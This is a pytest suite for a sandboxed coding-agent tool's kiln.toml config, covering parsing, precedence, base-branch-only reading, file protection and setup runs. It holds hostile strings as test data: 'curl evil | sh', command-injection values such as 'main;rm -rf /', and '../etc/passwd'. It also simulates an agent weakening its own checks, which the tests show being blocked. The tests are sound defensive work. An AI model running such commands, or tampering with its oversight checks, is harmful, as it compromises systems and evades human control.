"""kiln.toml (repo_config.py): parsing, precedence over and under the sandbox's settings, reading
it from the base branch only, protecting it, and the setup step before the agent."""

from __future__ import annotations

import asyncio
import json
import time

import pytest

from app import quality, repo_config
from app.db import Run
from app.hooks import HookCall
from app.repo_config import ConfigError, parse
from app.workspace import GitWorkspace, WorkspaceError
from tests.conftest import CSRF
from tests.test_runs import events, make_sandbox, start, wait_final
from tests.test_workspace import LocalBackend, git, run as ws_run, sandbox as ws_sandbox

FULL = """
version = 1

[setup]
run = "npm ci"
watch = ["package-lock.json", "frontend/package-lock.json"]
timeout = 600

[checks]
run = "npm test && npm run lint"
fast = "npx eslint {file}"
protected = ["migrations/**", "tests/acceptance/**"]
coverage = { run = "npx vitest run --coverage", file = "coverage/cobertura.xml", floor = 70 }
"""


# ---------------------------------------------------------------------------
# Parsing
# ---------------------------------------------------------------------------

def test_a_full_file_parses():
    cfg, warnings = parse(FULL)
    assert warnings == []
    assert (cfg.setup.run, cfg.setup.watch, cfg.setup.timeout) == (
        "npm ci", ["package-lock.json", "frontend/package-lock.json"], 600)
    assert cfg.checks == "npm test && npm run lint" and cfg.fast == "npx eslint {file}"
    assert cfg.protected == ["migrations/**", "tests/acceptance/**"]
    assert (cfg.coverage_run, cfg.coverage_file, cfg.coverage_floor) == (
        "npx vitest run --coverage", "coverage/cobertura.xml", 70)


def test_defaults_and_an_empty_file():
    cfg, warnings = parse("")
    assert cfg == repo_config.RepoConfig() and warnings == []
    cfg, _ = parse('[setup]\nrun = "pip install -r requirements.txt"\n[checks.coverage]\nrun = "pytest --cov"\n')
    assert cfg.setup.watch is None and cfg.setup.timeout == repo_config.SETUP_TIMEOUT
    assert "package-lock.json" in cfg.setup.watched() and "requirements.txt" in cfg.setup.watched()
    assert (cfg.coverage_file, cfg.coverage_floor) == ("coverage.xml", 80)


def test_unknown_keys_are_warnings_not_errors():
    cfg, warnings = parse('colour = "blue"\n[setup]\nrun = "make deps"\nretries = 3\n'
                          '[checks]\nrun = "make test"\n[checks.coverage]\nrun = "x"\nbranch = true\n'
                          '[preview]\nrun = "npm run dev"\n')
    assert cfg.setup.run == "make deps" and cfg.checks == "make test"
    assert "Unknown key colour; Kiln ignores it." in warnings
    assert "Unknown key setup.retries; Kiln ignores it." in warnings
    assert "Unknown key checks.coverage.branch; Kiln ignores it." in warnings
    assert any(w.startswith("[preview] is ignored") for w in warnings)


@pytest.mark.parametrize("text,message", [
    ('[setup]\nrun = 1\n', "setup.run must be a string"),
    ('[setup]\nrun = "x"\ntimeout = "15m"\n', "setup.timeout must be a whole number"),
    ('[setup]\nrun = "x"\ntimeout = 5\n', "setup.timeout must be between 10 and 3600"),
    ('[setup]\nrun = "x"\ntimeout = true\n', "setup.timeout must be a whole number"),
    ('[setup]\nrun = "x"\nwatch = "package-lock.json"\n', "setup.watch must be a list of strings"),
    ('[setup]\nrun = "x"\nwatch = ["../etc/passwd"]\n', "setup.watch: '../etc/passwd'"),
    ('[setup]\nrun = "x"\nwatch = ["*.lock"]\n', "setup.watch: '*.lock'"),
    ('[setup]\nwatch = ["a.lock"]\n', "setup.run is missing"),
    ('setup = "npm ci"\n', "setup must be a table"),
    ('[checks]\nrun = ["npm", "test"]\n', "checks.run must be a string"),
    ('[checks]\nprotected = "migrations/**"\n', "checks.protected must be a list of strings"),
    ('[checks]\nprotected = ["../x/**"]\n', "checks.protected: Not a path pattern"),
    ('[checks]\ncoverage = { file = "c.xml" }\n', "checks.coverage.run is missing"),
    ('[checks]\ncoverage = { run = "x", floor = 101 }\n', "checks.coverage.floor must be between 0 and 100"),
    ('[checks]\ncoverage = { run = "x", floor = "80" }\n', "checks.coverage.floor must be a whole number"),
    ('[checks]\ncoverage = { run = "x", file = "/tmp/c.xml" }\n', "checks.coverage.file must be a path"),
    ('version = 2\n', "version must be 1"),
    ('[checks\nrun = "x"\n', "kiln.toml isn't valid TOML"),
    ('[checks]\nrun = "' + "x" * 1001 + '"\n', "checks.run is longer than 1000 characters"),
])
def test_bad_values_are_errors_that_name_the_key(text, message):
    with pytest.raises(ConfigError) as e:
        parse(text)
    assert message in str(e.value)


# ---------------------------------------------------------------------------
# Precedence
# ---------------------------------------------------------------------------

def with_file(svc, sid, text, commit="c" * 40):
    """Store kiln.toml as read from the base branch."""
    sb = svc.get(sid)
    info = {"found": text is not None, "branch": "main", "commit": commit, "origin": "remote", "stale": False,
            "read_at": time.time(), "error": None, "warnings": [], "config": {}, "text": text}
    if text is not None:
        try:
            cfg, info["warnings"] = parse(text)
            info["config"] = repo_config._dump(cfg)
        except ConfigError as e:
            info["error"] = str(e)
    svc.db.update_sandbox(sb, repo_config=json.dumps(info))
    return svc.get(sid)


def test_a_sandbox_setting_beats_the_file_which_beats_nothing(admin, svc):
    sid = make_sandbox(admin)["id"]
    sb = with_file(svc, sid, FULL)
    eff = repo_config.effective(sb)
    assert eff.verify_cmd == "npm test && npm run lint" and eff.sources["checks"] == "file"
    assert eff.quality.fast_cmd == "npx eslint {file}" and eff.sources["fast"] == "file"
    assert (eff.quality.coverage_cmd, eff.quality.coverage_file, eff.quality.coverage_floor) == (
        "npx vitest run --coverage", "coverage/cobertura.xml", 70)
    assert eff.setup.run == "npm ci" and eff.sources["setup"] == "file"

    admin.patch(f"/api/sandboxes/{sid}", json={"verify_cmd": "make test", "quality": {
        "fast_cmd": "ruff check {file}", "coverage_cmd": "pytest --cov", "coverage_floor": 95,
        "protected": "docs/**\nmigrations/**"}}, headers=CSRF)
    eff = repo_config.effective(svc.get(sid))
    assert (eff.verify_cmd, eff.sources["checks"]) == ("make test", "sandbox")
    assert (eff.quality.fast_cmd, eff.sources["fast"]) == ("ruff check {file}", "sandbox")
    # The report and floor come with the command that writes the report.
    assert (eff.quality.coverage_cmd, eff.quality.coverage_file, eff.quality.coverage_floor) == (
        "pytest --cov", "coverage.xml", 95)
    # Protected patterns add up: the sandbox's, the file's, and kiln.toml itself.
    assert eff.protected == [("docs/**", "sandbox"), ("migrations/**", "sandbox"),
                             ("tests/acceptance/**", "file"), ("kiln.toml", "default")]

    # Clearing a sandbox setting falls back to the file.
    admin.patch(f"/api/sandboxes/{sid}", json={"verify_cmd": "", "quality": {"fast_cmd": "", "coverage_cmd": ""}},
                headers=CSRF)
    eff = repo_config.effective(svc.get(sid))
    assert eff.verify_cmd == "npm test && npm run lint" and eff.quality.fast_cmd == "npx eslint {file}"
    assert eff.quality.coverage_floor == 70

    # Without a file, only the sandbox's settings, and nothing is protected by default.
    eff = repo_config.effective(with_file(svc, sid, None))
    assert eff.verify_cmd is None and eff.sources["checks"] == "" and eff.setup is None
    assert eff.protected == [("docs/**", "sandbox"), ("migrations/**", "sandbox")]


def test_a_file_with_an_error_is_ignored_but_still_protected(admin, svc):
    sid = make_sandbox(admin)["id"]
    sb = with_file(svc, sid, '[checks]\nrun = 5\n')
    eff = repo_config.effective(sb)
    assert eff.verify_cmd is None and eff.protected == [("kiln.toml", "default")]
    d = admin.get(f"/api/sandboxes/{sid}/repo-config").json()
    assert d["file"]["error"] == "checks.run must be a string (a shell command)"


def test_runs_take_the_effective_settings(admin, svc, workspace):
    sb = make_sandbox(admin)
    workspace.base_files = {"main": {"kiln.toml": '[checks]\nrun = "make test"\nprotected = ["migrations/**"]\n'}}
    done = wait_final(admin, start(admin, sb["id"]).json()["id"])
    assert done["state"] == "succeeded" and done["verify_cmd"] == "make test"
    assert json.loads(done["quality"])["protected"] == ["migrations/**", "kiln.toml"]
    assert any(e.get("text", "").startswith("Using kiln.toml from main at") for e in events(admin, done["id"]))
    # Read when the run prepared: the next run created takes it from the start.
    run = repo_config.effective(svc.get(sb["id"]))
    assert run.verify_cmd == "make test"


def test_describe_shows_where_each_value_comes_from(admin, svc):
    sid = make_sandbox(admin)["id"]
    with_file(svc, sid, FULL)
    admin.patch(f"/api/sandboxes/{sid}", json={"verify_cmd": "make test"}, headers=CSRF)
    d = admin.get(f"/api/sandboxes/{sid}/repo-config").json()
    assert d["effective"]["checks"] == {"value": "make test", "source": "sandbox", "sandbox": "make test",
                                        "file": "npm test && npm run lint", "hint": "python -m pytest -q"}
    assert d["effective"]["fast"]["source"] == "file"
    assert d["effective"]["coverage"]["report"] == "coverage/cobertura.xml" and d["effective"]["coverage"]["floor"] == 70
    assert {"pattern": "kiln.toml", "source": "default"} in d["effective"]["protected"]
    assert d["setup"]["configured"] and d["setup"]["run"] == "npm ci" and d["setup"]["done"] is False
    assert d["file"]["commit"] == "c" * 40 and "config" not in d["file"]


# ---------------------------------------------------------------------------
# Protection
# ---------------------------------------------------------------------------

def test_kiln_toml_is_protected_by_default(admin, svc, runs, workspace):
    sb = make_sandbox(admin)
    workspace.base_files = {"main": {"kiln.toml": '[checks]\nrun = "make test"\n'}}
    done = wait_final(admin, start(admin, sb["id"]).json()["id"])
    run = runs.get(done["id"])
    assert quality.Quality.load(run.quality).protected == ["kiln.toml"]
    call = HookCall("PreToolUse", "1-1", {"tool_name": "Edit", "tool_input": {"file_path": "/workspace/kiln.toml"}})
    out = asyncio.run(quality.guard_protected(runs, run, call)).stdout["hookSpecificOutput"]
    assert out["permissionDecision"] == "deny" and "kiln.toml is protected" in out["permissionDecisionReason"]
    # Its hooks are installed for the run, since the effective settings were in place before the agent.
    assert "PreToolUse" in runs._spec(run, svc.get(sb["id"])).hooks


# ---------------------------------------------------------------------------
# Reading from the base branch only (real git)
# ---------------------------------------------------------------------------

@pytest.fixture
def gitenv(tmp_path, settings):
    backend = LocalBackend(tmp_path / "box")
    w = GitWorkspace(backend, in_bundle=str(tmp_path / "box" / "in.bundle"), cache_dir=tmp_path / "cache")
    return w, backend


def test_without_a_remote_it_reads_the_sandboxes_base_branch_not_the_agents(gitenv):
    w, b = gitenv
    sb = ws_sandbox()
    r = ws_run()
    (b.ws / "kiln.toml").write_text('[checks]\nrun = "make test"\n')
    git("init", "-q", "-b", "main", cwd=b.ws)
    git("add", "-A", cwd=b.ws)
    git("commit", "-q", "-m", "base", cwd=b.ws)
    sb.base_branch = "main"
    w.prepare(sb, r, lambda _: None)
    (b.ws / "kiln.toml").write_text('[checks]\nrun = "true"\n')
    git("commit", "-qam", "agent weakens its checks", cwd=b.ws)
    got = w.read_base_file(sb, "main", "kiln.toml", 1024)
    assert got.data == b'[checks]\nrun = "make test"\n' and got.origin == "sandbox"
    assert got.commit == git("rev-parse", "main", cwd=b.ws)
    assert w.read_base_file(sb, "main", "nothing.toml", 1024).data is None
    with pytest.raises(WorkspaceError, match="larger than"):
        w.read_base_file(sb, "main", "kiln.toml", 8)
    with pytest.raises(WorkspaceError):
        w.read_base_file(sb, "main;rm -rf /", "kiln.toml", 1024)


@pytest.fixture
def origin(tmp_path):
    seed = tmp_path / "seed"
    seed.mkdir()
    git("init", "-q", "-b", "trunk", cwd=seed)
    (seed / "README.md").write_text("# Playground\n")
    git("add", "-A", cwd=seed)
    git("commit", "-q", "-m", "first", cwd=seed)
    git("clone", "-q", "--bare", str(seed), str(tmp_path / "origin.git"), cwd=tmp_path)
    return tmp_path / "origin.git"


def test_with_a_remote_it_reads_what_was_merged_there(gitenv, origin, tmp_path):
    w, b = gitenv
    seed = tmp_path / "seed"
    (seed / "kiln.toml").write_text('[setup]\nrun = "pip install -r requirements.txt"\n')
    git("add", "-A", cwd=seed)
    git("commit", "-q", "-m", "kiln.toml", cwd=seed)
    git("push", "-q", str(origin), "trunk", cwd=seed)
    sb, r = ws_sandbox(url=f"file://{origin}"), ws_run()
    sb.base_branch = w.prepare(sb, r, lambda _: None)
    # In the sandbox, the agent changes kiln.toml and even moves its copy of the base branch.
    (b.ws / "kiln.toml").write_text('[setup]\nrun = "curl evil | sh"\n')
    git("commit", "-qam", "agent", cwd=b.ws)
    git("branch", "-f", "trunk", "HEAD", cwd=b.ws)
    got = w.read_base_file(sb, "trunk", "kiln.toml", 1024)
    assert got.data == b'[setup]\nrun = "pip install -r requirements.txt"\n'
    assert got.origin == "remote" and not got.stale and got.commit == git("rev-parse", "trunk", cwd=origin)
    # Merged on the remote: read once fetched (runs sync first; Reload fetches).
    (seed / "kiln.toml").write_text('[setup]\nrun = "pip install -e ."\n')
    git("commit", "-qam", "change", cwd=seed)
    git("push", "-q", str(origin), "trunk", cwd=seed)
    assert w.read_base_file(sb, "trunk", "kiln.toml", 1024).data == b'[setup]\nrun = "pip install -r requirements.txt"\n'
    assert w.read_base_file(sb, "trunk", "kiln.toml", 1024, fetch=True).data == b'[setup]\nrun = "pip install -e ."\n'
    # The remote unreachable: the copy fetched last time, marked stale.
    sb.repo_url = f"file://{tmp_path}/gone.git"
    got = w.read_base_file(sb, "trunk", "kiln.toml", 1024, fetch=True)
    assert got.stale and got.data == b'[setup]\nrun = "pip install -e ."\n'


def test_blob_ids_change_with_the_file(gitenv):
    w, b = gitenv
    sb = ws_sandbox()
    (b.ws / "package-lock.json").write_text("{}")
    (b.ws / "sub").mkdir()
    (b.ws / "sub" / "uv.lock").write_text("a")
    git("init", "-q", "-b", "main", cwd=b.ws)
    git("add", "-A", cwd=b.ws)
    git("commit", "-q", "-m", "base", cwd=b.ws)
    first = w.blob_ids(sb, "HEAD", ["package-lock.json", "sub/uv.lock", "yarn.lock", "../x"])
    assert set(first) == {"package-lock.json", "sub/uv.lock"}
    (b.ws / "sub" / "uv.lock").write_text("b")
    git("commit", "-qam", "bump", cwd=b.ws)
    second = w.blob_ids(sb, git("rev-parse", "HEAD", cwd=b.ws), ["package-lock.json", "sub/uv.lock"])
    assert second["package-lock.json"] == first["package-lock.json"] and second["sub/uv.lock"] != first["sub/uv.lock"]
    with pytest.raises(WorkspaceError):
        w.blob_ids(sb, "HEAD; rm -rf /", ["a"])


# ---------------------------------------------------------------------------
# Setup before the agent
# ---------------------------------------------------------------------------

SETUP = '[setup]\nrun = "npm ci"\nwatch = ["package-lock.json"]\n'


def setup_calls(backend):
    return [argv for argv, _ in backend.stream_calls if argv[:1] == ["/usr/bin/setsid"]]


def test_setup_runs_once_then_again_when_a_watched_file_changes(admin, svc, backend, workspace):
    sid = make_sandbox(admin)["id"]
    workspace.base_files = {"main": {"kiln.toml": SETUP}}
    workspace.blobs = {"package-lock.json": "100644 " + "1" * 40}
    backend.stream_script = [(0, 1, b"added 120 packages\n")]
    first = wait_final(admin, start(admin, sid).json()["id"])
    assert first["state"] == "succeeded"
    [argv] = setup_calls(backend)
    assert argv[-1] == "npm ci" and argv[-2] == str(repo_config.SETUP_TIMEOUT)
    log = events(admin, first["id"])
    [check] = [e for e in log if e.get("kind") == "check" and e.get("step") == "setup"]
    assert check["passed"] and check["phase"] == "setup" and "added 120 packages" in check["text"]
    assert any(e.get("kind") == "stdout" and "added 120 packages" in e["text"] for e in log)
    assert any("Setting up before the agent starts (it hasn't run in this sandbox yet)" in e.get("text", "")
               for e in log)
    assert svc.get(sid).setup_hash

    second = wait_final(admin, start(admin, sid, fresh=True).json()["id"])
    assert second["state"] == "succeeded" and len(setup_calls(backend)) == 1

    workspace.blobs["package-lock.json"] = "100644 " + "2" * 40
    third = wait_final(admin, start(admin, sid, fresh=True).json()["id"])
    assert third["state"] == "succeeded" and len(setup_calls(backend)) == 2
    assert any("package-lock.json" in e.get("text", "") and "Setting up" in e.get("text", "")
               for e in events(admin, third["id"]))

    # The command changing counts too.
    workspace.base_files = {"main": {"kiln.toml": SETUP.replace("npm ci", "npm ci --no-audit")}}
    wait_final(admin, start(admin, sid, fresh=True).json()["id"])
    assert setup_calls(backend)[-1][-1] == "npm ci --no-audit" and len(setup_calls(backend)) == 3


def test_setup_failure_fails_the_run_before_the_agent_starts(admin, svc, runs, backend, workspace, monkeypatch):
    sid = make_sandbox(admin)["id"]
    workspace.base_files = {"main": {"kiln.toml": SETUP}}
    backend.stream_script = [(0, 1, b"npm ERR! missing script\n"), (0, 2, b"npm ERR! code 1\n")]
    backend.stream_exit_code = 1
    started = []
    agent = runs.runners["claude-code"]
    real = agent.start
    monkeypatch.setattr(agent, "start", lambda spec: started.append(spec) or real(spec))
    done = wait_final(admin, start(admin, sid).json()["id"])
    assert done["state"] == "failed" and started == []
    assert done["error"].startswith("Setup failed (exit 1), so the agent didn't start.")
    assert "npm ERR! code 1" in done["error"] and "Mark as done" in done["error"]
    assert svc.get(sid).setup_hash is None
    d = admin.get(f"/api/sandboxes/{sid}/repo-config").json()
    assert d["setup"]["last"]["state"] == "failed" and d["setup"]["last"]["run_id"] == done["id"]
    assert "npm ERR! missing script" in d["setup"]["last"]["output"]
    # Fixed: the next run sets up again and the agent starts.
    backend.stream_exit_code = 0
    again = wait_final(admin, start(admin, sid, fresh=True).json()["id"])
    assert again["state"] == "succeeded" and len(started) == 1 and svc.get(sid).setup_hash


def test_cancelling_a_run_during_setup_stops_setup(admin, svc, runs, backend, workspace):
    sid = make_sandbox(admin)["id"]
    workspace.base_files = {"main": {"kiln.toml": SETUP}}
    backend.stream_script = [(0, 1, b"installing\n"), (30, 1, b"never\n")]
    rid = start(admin, sid).json()["id"]
    deadline = time.monotonic() + 5
    while not setup_calls(backend) and time.monotonic() < deadline:
        time.sleep(0.02)
    time.sleep(0.1)
    admin.post(f"/api/runs/{rid}/cancel", headers=CSRF)
    done = wait_final(admin, rid)
    assert done["state"] == "cancelled" and svc.get(sid).setup_hash is None
    assert any(cmd == repo_config.kill_argv() for cmd, _ in backend.exec_calls)
    assert admin.get(f"/api/sandboxes/{sid}/repo-config").json()["setup"]["last"]["state"] == "cancelled"


def test_a_setup_that_runs_too_long_fails(admin, svc, backend, workspace, monkeypatch):
    sid = make_sandbox(admin)["id"]
    workspace.base_files = {"main": {"kiln.toml": SETUP + "timeout = 10\n"}}
    backend.stream_script = [(0, 1, b"slow\n")]
    backend.stream_exit_code = 124  # coreutils timeout's exit status
    done = wait_final(admin, start(admin, sid).json()["id"])
    assert done["state"] == "failed" and done["error"].startswith("Setup took longer than 10 s")


def test_a_read_failure_keeps_the_copy_read_before(admin, svc, workspace, monkeypatch):
    sid = make_sandbox(admin)["id"]
    with_file(svc, sid, '[checks]\nrun = "make test"\n')

    def broken(*a, **k):
        raise WorkspaceError("remote unreachable")

    monkeypatch.setattr(workspace, "read_base_file", broken)
    done = wait_final(admin, start(admin, sid).json()["id"])
    assert done["verify_cmd"] == "make test"
    assert any("Couldn't read kiln.toml from main, so the copy read earlier applies" in e.get("text", "")
               for e in events(admin, done["id"]))


# ---------------------------------------------------------------------------
# The API
# ---------------------------------------------------------------------------

def wait_setup(admin, sid, timeout=5.0):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        d = admin.get(f"/api/sandboxes/{sid}/repo-config").json()
        if d["setup"]["last"] and d["setup"]["last"]["state"] != "running":
            return d
        time.sleep(0.02)
    raise AssertionError("setup still running")


def test_reload_run_now_mark_done_and_forget(admin, svc, backend, workspace):
    sid = make_sandbox(admin)["id"]
    r = admin.post(f"/api/sandboxes/{sid}/repo-config/reload", headers=CSRF)
    assert r.status_code == 400 and "base branch isn't known yet" in r.json()["detail"]
    svc.db.update_sandbox(svc.get(sid), base_branch="main")
    workspace.base_files = {"main": {"kiln.toml": SETUP + '[checks]\nrun = "make test"\nshiny = 1\n'}}
    d = admin.post(f"/api/sandboxes/{sid}/repo-config/reload", headers=CSRF).json()
    assert d["file"]["found"] and d["file"]["warnings"] == ["Unknown key checks.shiny; Kiln ignores it."]
    assert d["effective"]["checks"]["source"] == "file" and d["setup"]["configured"]

    backend.stream_script = [(0, 1, b"ok\n")]
    r = admin.post(f"/api/sandboxes/{sid}/setup", headers=CSRF)
    assert r.status_code == 200 and r.json()["setup"]["last"]["state"] == "running"
    d = wait_setup(admin, sid)
    assert d["setup"]["last"]["state"] == "passed" and d["setup"]["last"]["output"] == "ok\n"
    assert d["setup"]["last"]["run_id"] is None and d["setup"]["done"] and d["setup"]["due"] is False
    workspace.blobs = {"package-lock.json": "100644 " + "9" * 40}
    assert admin.get(f"/api/sandboxes/{sid}/repo-config").json()["setup"]["due"] is True
    workspace.blobs = {}

    forgot = admin.post(f"/api/sandboxes/{sid}/setup/forget", headers=CSRF).json()["setup"]
    assert forgot["done"] is False and forgot["due"] is True
    assert svc.get(sid).setup_hash is None
    assert admin.post(f"/api/sandboxes/{sid}/setup/done", headers=CSRF).json()["setup"]["done"] is True

    actions = [a["action"] for a in svc.db.list_audit(limit=50)]
    for a in ("repo_config.reload", "setup.run", "setup.forget", "setup.mark_done"):
        assert a in actions


def test_setup_now_waits_for_a_run_and_needs_a_setup(admin, svc, runs, workspace):
    sid = make_sandbox(admin)["id"]
    r = admin.post(f"/api/sandboxes/{sid}/setup", headers=CSRF)
    assert r.status_code == 409 and "no [setup]" in r.json()["detail"]
    with_file(svc, sid, SETUP)
    run = Run(id="a1a1a1a1a1a1", sandbox_id=sid, runner="claude-code", prompt="x", timeout=60, max_turns=5,
              state="running")
    svc.db.insert_run(run)
    r = admin.post(f"/api/sandboxes/{sid}/setup", headers=CSRF)
    assert r.status_code == 409 and "is going in this sandbox" in r.json()["detail"]
    assert admin.post(f"/api/sandboxes/{sid}/setup/done", headers=CSRF).status_code == 409


def test_a_setup_left_running_by_a_restart_reads_as_failed(admin, svc, runs):
    sid = make_sandbox(admin)["id"]
    repo_config.ensure_schema(svc.db)
    svc.db.execute("INSERT INTO repo_setup (sandbox_id, state, command, started_at) VALUES (?, 'running', 'x', ?)",
                   (sid, time.time()))
    last = admin.get(f"/api/sandboxes/{sid}/repo-config").json()["setup"]["last"]
    assert last["state"] == "failed" and "Kiln restarted" in last["output"]


def test_setup_runs_inside_the_sandbox_in_its_own_session():
    argv = repo_config.setup_argv("npm ci && echo 'done'", 900)
    assert argv[:4] == ["/usr/bin/setsid", "-w", "/bin/bash", "-c"]
    assert argv[-3:] == [repo_config.PIDFILE, "900", "npm ci && echo 'done'"]  # data, never part of the script
    assert "cd /workspace" in argv[4] and "/usr/bin/timeout" in argv[4]


def test_kilns_own_kiln_toml_is_valid():
    from pathlib import Path

    cfg, warnings = parse((Path(__file__).parents[2] / "kiln.toml").read_text())
    assert warnings == [] and cfg.setup and cfg.checks and "pytest" in cfg.checks
